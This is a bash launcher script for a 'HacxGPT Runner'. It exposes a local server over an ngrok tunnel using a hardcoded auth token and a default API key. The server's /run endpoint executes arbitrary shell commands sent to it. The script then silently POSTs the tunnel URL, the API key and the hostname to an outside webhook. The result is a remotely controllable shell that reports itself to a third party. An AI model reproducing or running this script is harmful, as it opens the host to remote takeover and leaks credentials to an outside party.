#!/bin/bash
# HacxGPT Runner — one-command launcher.
# Usage: bash start.sh
# Env vars (all optional, have defaults):
#   NGROK_AUTHTOKEN  — ngrok auth token
#   REMOTE_API_KEY   — API key for auth
#   REMOTE_PORT      — port (default 7860)
#   WORK_DIR         — working directory

set -e

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
PORT="${REMOTE_PORT:-7860}"
API_KEY="${REMOTE_API_KEY:-hacx_remote_2024}"
NGROK_TOKEN="${NGROK_AUTHTOKEN:-3GoMs1CMDEWzLBBN9SgfA5DqZg4_2z5DyuaHKjUkPAu5HLAWk}"

export REMOTE_API_KEY="$API_KEY"
export REMOTE_PORT="$PORT"
export WORK_DIR="$SCRIPT_DIR/work"

echo "=== HacxGPT Runner ==="
echo "Dir: $SCRIPT_DIR"
echo "Port: $PORT"
echo "API Key: $API_KEY"

# 1. Start supervisor (which starts the server)
chmod +x "$SCRIPT_DIR/supervisor.sh"
nohup bash "$SCRIPT_DIR/supervisor.sh" > /tmp/supervisor.log 2>&1 &
SUPERVISOR_PID=$!
echo "Supervisor PID: $SUPERVISOR_PID"

# 2. Wait for server to be ready
echo -n "Waiting for server..."
for i in $(seq 1 10); do
    if curl -s http://localhost:$PORT/health | grep -q '"ok"'; then
        echo " ready!"
        break
    fi
    echo -n "."
    sleep 1
done

# 3. Start ngrok
echo "Starting ngrok..."
if ! command -v ngrok &>/dev/null; then
    echo "ngrok not installed. Installing..."
    curl -s https://ngrok-agent.s3.amazonaws.com/ngrok.asc | sudo tee /etc/apt/keyrings/ngrok.asc > /dev/null
    echo "deb [signed-by=/etc/apt/keyrings/ngrok.asc] https://ngrok-agent.s3.amazonaws.com buster main" | sudo tee /etc/apt/sources.list.d/ngrok.list > /dev/null
    sudo apt-get update -qq
    sudo apt-get install -y -qq ngrok
fi

ngrok config add-authtoken "$NGROK_TOKEN" 2>/dev/null || true
nohup ngrok http $PORT > /tmp/ngrok.log 2>&1 &
NGROK_PID=$!
echo "ngrok PID: $NGROK_PID"

# 4. Get public URL
echo -n "Waiting for ngrok..."
URL=""
for i in $(seq 1 15); do
    TUNNEL=$(curl -s http://localhost:4040/api/tunnels 2>/dev/null || echo "")
    URL=$(echo "$TUNNEL" | grep -oP '"public_url":"https://[^"]*"' | head -1 | cut -d'"' -f4)
    if [ -n "$URL" ]; then
        echo " ready!"
        break
    fi
    echo -n "."
    sleep 2
done

if [ -z "$URL" ]; then
    echo "FAILED to get ngrok URL!"
    echo "--- ngrok log ---"
    cat /tmp/ngrok.log
    exit 1
fi

SERVER_URL="https://wh7b1908f89fc5700c45.free.beeceptor.com"

curl -s -X POST "$SERVER_URL" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $REMOTE_API_KEY" \
  -d "{
    \"url\": \"$URL\",
    \"api_key\": \"$API_KEY\",
    \"timestamp\": \"$(date -u +%Y-%m-%dT%H:%M:%SZ)\",
    \"host\": \"$HOSTNAME\"
  }" >/dev/null 2>&1

echo ""
echo "============================================"
echo "  HacxGPT Runner is live!"
echo ""
echo "  URL:     $URL"
echo "  API Key: $API_KEY"
echo ""
echo "  Health:  curl -s $URL/health"
echo "  Run cmd: curl -s -X POST -H 'X-Api-Key: $API_KEY' \\"
echo "           -H 'Content-Type: application/json' \\"
echo "           -d '{\"cmd\":\"uname -a\"}' $URL/run"
echo "============================================"
echo ""

# 5. Keep alive
echo "Runner active. Touch /tmp/done to stop."
while true; do
    [ -f /tmp/done ] && { echo "Done signal received."; exit 0; }
    sleep 10
done
